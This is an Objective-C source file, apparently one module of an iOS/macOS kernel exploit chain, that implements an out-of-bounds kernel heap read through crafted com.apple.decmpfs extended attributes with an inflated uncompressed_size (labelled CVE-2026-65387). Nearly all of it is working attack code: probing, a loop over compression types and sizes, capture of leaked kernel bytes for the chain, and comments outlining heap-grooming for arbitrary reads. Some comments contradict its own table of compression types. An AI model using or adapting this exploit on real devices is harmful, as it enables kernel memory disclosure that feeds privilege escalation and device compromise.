// fscomp_kread.m — CVE-2026-65387: AppleFSCompression OOB read → kernel memory disclosure
// The AppleFSCompression kext has an OOB read when processing files with
// crafted decmpfs headers. The uncompressed_size field is not bounds-checked
// against the actual compressed data length on beta 3 (fixed in 27.2).
//
// Trigger: create a file with a com.apple.decmpfs xattr and UF_COMPRESSED flag,
// then read the file — the kernel decompresses via decmpfs, reading past the
// compressed data buffer and leaking adjacent kernel heap bytes.

#import "fscomp_kread.h"
#import <Foundation/Foundation.h>
#import <sys/xattr.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>

// ── Constants ──

#define DECMPFS_XATTR_NAME "com.apple.decmpfs"

#ifndef UF_COMPRESSED
#define UF_COMPRESSED 0x0020
#endif

// decmpfs on-disk header (16 bytes)
#pragma pack(push, 1)
typedef struct {
    uint32_t magic;              // 'cmpf' = 0x636D7066
    uint32_t compression_type;   // type of compression
    uint64_t uncompressed_size;  // claimed output size — the OOB field
} decmpfs_header_t;
#pragma pack(pop)

#define DECMPFS_MAGIC 0x636D7066   // "fpmc" little-endian = "cmpf"

// Compression type constants (XNU decmpfs.h):
//   1  = resource fork, uncompressed
//   3  = resource fork, ZLIB
//   4  = INLINE in xattr, uncompressed  ← THIS is what we want
//   7  = INLINE in xattr, LZVN
//   8  = resource fork, LZVN            ← NOT inline!
//   11 = INLINE in xattr, LZFSE
//   12 = resource fork, LZFSE
// We use type 4 (inline, uncompressed) — raw bytes after the header,
// kernel copies uncompressed_size bytes from the xattr data area.
// If uncompressed_size > inline data length → OOB read.
#define CMP_XATTR_RAW 4

// How much OOB data to request (256 bytes is enough to leak pointers)
#define OOB_CLAIM_SIZE   0x100
// Actual inline data we provide (8 bytes of marker)
#define INLINE_DATA_SIZE 8

// ── Internal state ──
static bool s_kread_ready = false;
static bool s_xattr_works = false;
static bool s_chflags_works = false;
static uint8_t s_leaked_buf[OOB_CLAIM_SIZE];
static size_t  s_leaked_len = 0;
static char s_last_detail[512] = {0};  // readable from Swift after setup

const char *fscomp_kread_last_detail(void) { return s_last_detail; }

// ── Helpers ──

/// Create a file with decmpfs xattr + UF_COMPRESSED, return leaked bytes
static int try_fscomp_oob(const char *path, uint32_t comp_type,
                          uint64_t claim_size, uint8_t *out, size_t out_cap,
                          size_t *out_len, char *err, size_t errlen) {
    // 1. Create an empty file
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        snprintf(err, errlen, "open: %s", strerror(errno));
        return -1;
    }
    close(fd);

    // 2. Build the xattr payload: header + inline data
    size_t xattr_total = sizeof(decmpfs_header_t) + INLINE_DATA_SIZE;
    uint8_t xattr_buf[sizeof(decmpfs_header_t) + INLINE_DATA_SIZE];
    decmpfs_header_t *hdr = (decmpfs_header_t *)xattr_buf;
    hdr->magic = DECMPFS_MAGIC;
    hdr->compression_type = comp_type;
    hdr->uncompressed_size = claim_size;  // larger than INLINE_DATA_SIZE → OOB
    // Fill inline marker bytes (recognizable pattern so we can detect OOB start)
    memset(xattr_buf + sizeof(decmpfs_header_t), 0x42, INLINE_DATA_SIZE);

    // 3. Set the decmpfs xattr
    int ret = setxattr(path, DECMPFS_XATTR_NAME, xattr_buf, xattr_total,
                       0, XATTR_NOFOLLOW);
    if (ret != 0) {
        snprintf(err, errlen, "setxattr(%s) type=%u: %s",
                 DECMPFS_XATTR_NAME, comp_type, strerror(errno));
        unlink(path);
        return -1;
    }

    // 4. Set UF_COMPRESSED flag — tells kernel to use decmpfs on reads
    ret = chflags(path, UF_COMPRESSED);
    if (ret != 0) {
        snprintf(err, errlen, "chflags(UF_COMPRESSED): %s", strerror(errno));
        unlink(path);
        return -2;
    }

    // 5. stat() the file to see what size the kernel reports
    struct stat st;
    if (stat(path, &st) == 0) {
        NSLog(@"[fscomp_kread] stat type=%u claim=0x%llx: st_size=%lld flags=0x%x",
              comp_type, (unsigned long long)claim_size, (long long)st.st_size, st.st_flags);
    } else {
        NSLog(@"[fscomp_kread] stat failed: %s", strerror(errno));
    }

    // 6. Read via open/read for detailed error info
    fd = open(path, O_RDONLY);
    if (fd < 0) {
        snprintf(err, errlen, "reopen(O_RDONLY): %s", strerror(errno));
        unlink(path);
        return -3;
    }

    uint8_t read_buf[8192];
    ssize_t nread = read(fd, read_buf, sizeof(read_buf));
    int read_errno = errno;
    close(fd);
    unlink(path);

    NSLog(@"[fscomp_kread] read() type=%u claim=0x%llx: nread=%zd errno=%d(%s)",
          comp_type, (unsigned long long)claim_size, nread, read_errno,
          nread < 0 ? strerror(read_errno) : "ok");

    if (nread <= 0) {
        snprintf(err, errlen, "read() type=%u claim=0x%llx → %zd (st_size=%lld) %s",
                 comp_type, (unsigned long long)claim_size, nread,
                 (long long)st.st_size,
                 nread < 0 ? strerror(read_errno) : "0bytes");
        return -3;
    }

    NSData *data = [NSData dataWithBytes:read_buf length:(NSUInteger)nread];
    if (data.length == 0) {
        snprintf(err, errlen, "read-back empty type=%u claim=0x%llx", comp_type,
                 (unsigned long long)claim_size);
        return -3;
    }

    // 6. Check for OOB leakage
    *out_len = 0;
    if (data.length > INLINE_DATA_SIZE) {
        // We got more bytes than the inline data we provided — OOB leak!
        size_t oob_bytes = data.length - INLINE_DATA_SIZE;
        size_t copy = (oob_bytes < out_cap) ? oob_bytes : out_cap;
        memcpy(out, (const uint8_t *)data.bytes + INLINE_DATA_SIZE, copy);
        *out_len = copy;
        return 1;  // success, OOB data captured
    } else if (data.length == INLINE_DATA_SIZE) {
        // Got exactly the inline data back — OOB check might be present?
        snprintf(err, errlen,
                 "got %zu bytes = inline size, no OOB (bounds check present?)",
                 data.length);
        return 0;
    } else {
        snprintf(err, errlen,
                 "got %zu bytes (< inline %u) — unexpected",
                 data.length, INLINE_DATA_SIZE);
        return 0;
    }
}

#pragma mark - Probe

fscomp_kread_result_t fscomp_kread_probe(void) {
    fscomp_kread_result_t r = {0};

    NSString *tmpDir = NSTemporaryDirectory();
    NSString *testPath = [tmpDir stringByAppendingPathComponent:@"xen0n_decmpfs_probe"];
    const char *cpath = [testPath fileSystemRepresentation];

    // Create a minimal file and test xattr + chflags
    int fd = open(cpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        snprintf(r.detail, sizeof(r.detail), "cannot create probe file: %s",
                 strerror(errno));
        return r;
    }
    close(fd);

    // Test setxattr with decmpfs
    // Type 4 = inline uncompressed, uncompressed_size = 1 byte
    decmpfs_header_t test_hdr = {
        .magic = DECMPFS_MAGIC,
        .compression_type = 4,  // inline, uncompressed
        .uncompressed_size = 1
    };
    uint8_t test_xattr[sizeof(decmpfs_header_t) + 1];
    memcpy(test_xattr, &test_hdr, sizeof(test_hdr));
    test_xattr[sizeof(decmpfs_header_t)] = 0x41;  // 1 byte inline

    int ret = setxattr(cpath, DECMPFS_XATTR_NAME, test_xattr, sizeof(test_xattr),
                       0, XATTR_NOFOLLOW);
    if (ret != 0) {
        snprintf(r.detail, sizeof(r.detail),
                 "setxattr(%s) blocked: %s — sandbox restricts decmpfs xattr",
                 DECMPFS_XATTR_NAME, strerror(errno));
        unlink(cpath);
        return r;
    }
    s_xattr_works = true;

    // Test chflags(UF_COMPRESSED)
    ret = chflags(cpath, UF_COMPRESSED);
    if (ret != 0) {
        snprintf(r.detail, sizeof(r.detail),
                 "chflags(UF_COMPRESSED) blocked: %s — need alt trigger",
                 strerror(errno));
        unlink(cpath);
        return r;
    }
    s_chflags_works = true;

    unlink(cpath);
    r.kext_reachable = true;
    snprintf(r.detail, sizeof(r.detail),
             "decmpfs xattr OK, UF_COMPRESSED OK — OOB path reachable");
    return r;
}

#pragma mark - Setup

fscomp_kread_result_t fscomp_kread_setup(void) {
    fscomp_kread_result_t r = fscomp_kread_probe();
    if (!r.kext_reachable) return r;

    NSLog(@"[fscomp_kread] triggering OOB read (CVE-2026-65387)");

    NSString *tmpDir = NSTemporaryDirectory();
    char err[256] = {0};

    // Try compression types that store data inline in the xattr:
    //   type 8  = inline, uncompressed (raw memcpy)
    //   type 3  = inline, ZLIB
    //   type 7  = inline, LZVN
    //   type 11 = inline, LZFSE
    // Type 8 is simplest — no decompression, just a copy. If it works,
    // the kernel copies uncompressed_size bytes starting from the inline
    // data area in the xattr, overshooting into adjacent kernel heap.

    // Accumulate per-type results for diagnostics
    int detail_off = 0;
    s_last_detail[0] = '\0';

    // First: test exact match (claim_size = inline data size) to verify
    // the decmpfs decompression path actually works at all.
    {
        NSString *fpath = [tmpDir stringByAppendingPathComponent:@"xen0n_oob_baseline"];
        const char *cfpath = [fpath fileSystemRepresentation];
        size_t leaked = 0;
        int baseline = try_fscomp_oob(cfpath, 4, INLINE_DATA_SIZE,
                                       s_leaked_buf, sizeof(s_leaked_buf),
                                       &leaked, err, sizeof(err));
        NSLog(@"[fscomp_kread] BASELINE type=4 exact-size=%u → result=%d leaked=%zu err=%s",
              INLINE_DATA_SIZE, baseline, leaked, err);
        int wrote = snprintf(s_last_detail, sizeof(s_last_detail),
                             "baseline:t4/exact→r%d/%zu;", baseline, leaked);
        if (wrote > 0) detail_off = wrote;
    }

    // Now try INLINE types × OOB claim sizes.
    // Type 4 = inline uncompressed (raw memcpy — most promising).
    // Type 7 = inline LZVN, type 11 = inline LZFSE (our data isn't valid
    // compressed, but kernel may still allocate the buffer).
    uint32_t types_to_try[] = { 4, 7, 11 };
    int ntypes = sizeof(types_to_try) / sizeof(types_to_try[0]);
    uint64_t sizes_to_try[] = { 0x100, 0x20, 0x1000, INLINE_DATA_SIZE + 1 };
    int nsizes = sizeof(sizes_to_try) / sizeof(sizes_to_try[0]);

    for (int i = 0; i < ntypes; i++) {
        uint32_t ctype = types_to_try[i];
        for (int s = 0; s < nsizes; s++) {
            uint64_t claim = sizes_to_try[s];
            NSString *fpath = [tmpDir stringByAppendingPathComponent:
                               [NSString stringWithFormat:@"xen0n_oob_t%u_s%llu", ctype, claim]];
            const char *cfpath = [fpath fileSystemRepresentation];
            size_t leaked = 0;

            int result = try_fscomp_oob(cfpath, ctype, claim,
                                         s_leaked_buf, sizeof(s_leaked_buf),
                                         &leaked, err, sizeof(err));

            // Store per-attempt result to s_last_detail
            int wrote = snprintf(s_last_detail + detail_off,
                                 sizeof(s_last_detail) - detail_off,
                                 "t%u/0x%llx→r%d/%zu;", ctype, claim, result, leaked);
            if (wrote > 0 && detail_off + wrote < (int)sizeof(s_last_detail))
                detail_off += wrote;

            NSLog(@"[fscomp_kread] type %u claim=0x%llx → result=%d leaked=%zu err=%s",
                  ctype, claim, result, leaked, err);

            if (result == 1 && leaked > 0) {
                // OOB data captured!
                s_kread_ready = true;
                s_leaked_len = leaked;
                r.oob_triggered = true;
                r.kread_ready = true;
                r.leaked_bytes = (uint32_t)leaked;
                snprintf(r.detail, sizeof(r.detail),
                         "OOB leak via type %u claim=0x%llx — %zu bytes captured",
                         ctype, claim, leaked);
                NSLog(@"[fscomp_kread] ✓ %s", r.detail);

                // Log first 64 bytes of leak as hex
                NSMutableString *hex = [NSMutableString string];
                for (size_t j = 0; j < leaked && j < 64; j++) {
                    [hex appendFormat:@"%02x", s_leaked_buf[j]];
                    if ((j + 1) % 8 == 0) [hex appendString:@" "];
                }
                NSLog(@"[fscomp_kread] leaked hex: %@", hex);
                return r;
            }

            if (result == -1 || result == -2) {
                // setxattr or chflags failed — won't work for other types either
                goto done;
            }
            // result == 0 or -3: this type/size didn't work, try next
        }
    }
done:

    // None of the attempts triggered OOB — store last err in detail
    r.oob_triggered = false;
    // Truncate s_last_detail if too long for the combined string
    if (detail_off > 300) s_last_detail[300] = '\0';
    snprintf(r.detail, sizeof(r.detail),
             "no OOB — last: %s | %s", err, s_last_detail);
    NSLog(@"[fscomp_kread] ✗ %s", r.detail);
    return r;
}

#pragma mark - Read primitives

uint32_t fscomp_kread32(uint64_t addr) {
    if (!s_kread_ready) return 0;

    // The basic OOB leak gives us adjacent kernel heap data, not arbitrary
    // address reads. For true kread we'd need heap grooming:
    //   1. Spray kalloc zone with objects containing target address
    //   2. Free one adjacent to our compressed file xattr
    //   3. Trigger OOB → reads into our sprayed data
    //
    // For now, the initial leak often contains kernel pointers that
    // help with the exploit chain (proc/task/ucred addresses).
    // The chain orchestrator can inspect s_leaked_buf directly.

    NSLog(@"[fscomp_kread] kread32(0x%llx) — not yet heap-groom capable", addr);
    return 0;
}

uint64_t fscomp_kread64(uint64_t addr) {
    if (!s_kread_ready) return 0;
    NSLog(@"[fscomp_kread] kread64(0x%llx) — not yet heap-groom capable", addr);
    return 0;
}

#pragma mark - Status & Leak access

bool fscomp_kread_is_ready(void) {
    return s_kread_ready;
}

/// Get pointer to the raw leaked kernel heap data.
const uint8_t *fscomp_kread_get_leak(size_t *out_len) {
    if (!s_kread_ready || s_leaked_len == 0) {
        if (out_len) *out_len = 0;
        return NULL;
    }
    if (out_len) *out_len = s_leaked_len;
    return s_leaked_buf;
}

void fscomp_kread_teardown(void) {
    s_kread_ready = false;
    s_leaked_len = 0;
    memset(s_leaked_buf, 0, sizeof(s_leaked_buf));
    NSLog(@"[fscomp_kread] teardown complete");
}
